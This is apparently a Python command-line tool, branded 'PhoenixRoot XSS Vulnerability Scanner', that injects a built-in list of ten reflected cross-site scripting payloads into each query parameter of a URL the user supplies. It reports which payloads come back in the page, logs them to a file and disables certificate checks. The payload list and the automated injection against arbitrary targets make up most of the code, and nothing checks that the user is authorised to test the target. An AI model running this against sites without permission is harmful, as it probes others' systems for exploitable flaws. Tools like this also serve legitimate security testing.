import sys
import os
import time
import argparse
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from rich.console import Console
from rich.text import Text
from rich.table import Table
from rich.progress import Progress

console = Console()

# Common XSS payloads for testing
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "javascript:alert('XSS')",
    "'\"><script>alert('XSS')</script>",
    "<details open ontoggle=alert('XSS')>",
    "<video><source onerror=alert('XSS')>",
    "<iframe src=\"javascript:alert('XSS')\">",
    "<body onload=alert('XSS')>",
    "\" onmouseover=\"alert('XSS')\" "
]

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    message = "Welcome Mr. fury577"
    colors = ["red", "gold1"]
    styled_text = Text()
    for i, char in enumerate(message):
        color = colors[i % 2]
        styled_text.append(char, style=f"bold {color}")
        console.print(styled_text, end="\r", soft_wrap=True)
        time.sleep(0.02)
    console.print("\n")
    time.sleep(0.3)
    console.rule("[bold red]PhoenixRoot XSS Vulnerability Scanner")

def scan_xss(url):
    parsed_url = urlparse(url)
    params = parse_qs(parsed_url.query)
    
    if not params:
        console.print("[bold red][!] Error: URL has no parameters to test (e.g., ?id=1).[/bold red]")
        return

    console.print(f"[bold yellow][*] Target:[/bold yellow] {url}")
    console.print(f"[bold yellow][*] Testing {len(params)} parameters with {len(XSS_PAYLOADS)} payloads each...[/bold yellow]\n")

    vulnerabilities = []

    with Progress() as progress:
        task = progress.add_task("[cyan]Scanning for XSS...", total=len(params) * len(XSS_PAYLOADS))
        
        for param in params:
            for payload in XSS_PAYLOADS:
                # Create a copy of the original parameters
                test_params = params.copy()
                # Inject payload into the current parameter
                test_params[param] = [payload]
                
                # Reconstruct the URL with the payload
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed_url._replace(query=new_query))
                
                try:
                    response = requests.get(test_url, timeout=5, verify=False)
                    # Check if the payload is reflected in the response body
                    if payload in response.text:
                        vulnerabilities.append((param, payload, test_url))
                except Exception as e:
                    pass
                
                progress.update(task, advance=1)

    if vulnerabilities:
        console.rule("[bold red]XSS Vulnerabilities Found")
        table = Table(show_header=True, header_style="bold magenta")
        table.add_column("Parameter", style="cyan")
        table.add_column("Payload", style="yellow")
        table.add_column("Status", style="bold red")

        for param, payload, _ in vulnerabilities:
            table.add_row(param, payload, "VULNERABLE (Reflected)")
        
        console.print(table)
        
        # Save results to a file
        with open("xss_results.txt", "w") as f:
            f.write(f"XSS Scan Results for {url}\n\n")
            for param, payload, v_url in vulnerabilities:
                f.write(f"Parameter: {param}\nPayload: {payload}\nURL: {v_url}\n\n")
        console.print("\n[bold green][+] Full results saved to xss_results.txt[/bold green]")
    else:
        console.print("\n[bold green][+] No reflected XSS vulnerabilities detected with current payloads.[/bold green]")

def main():
    parser = argparse.ArgumentParser(description="PhoenixRoot XSS Scanner - Test for reflected XSS")
    parser.add_argument("-u", "--url", help="Target URL with parameters (e.g., http://example.com/page?id=1)")
    args = parser.parse_args()

    banner()
    
    if args.url:
        scan_xss(args.url)
    else:
        console.print("[bold yellow][?] Enter target URL (with parameters): [/bold yellow]", end="")
        url = input()
        if url:
            scan_xss(url)
        else:
            console.print("[bold red][!] No URL provided. Exiting.[/bold red]")

if __name__ == "__main__":
    # Disable insecure request warnings for testing
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    main()
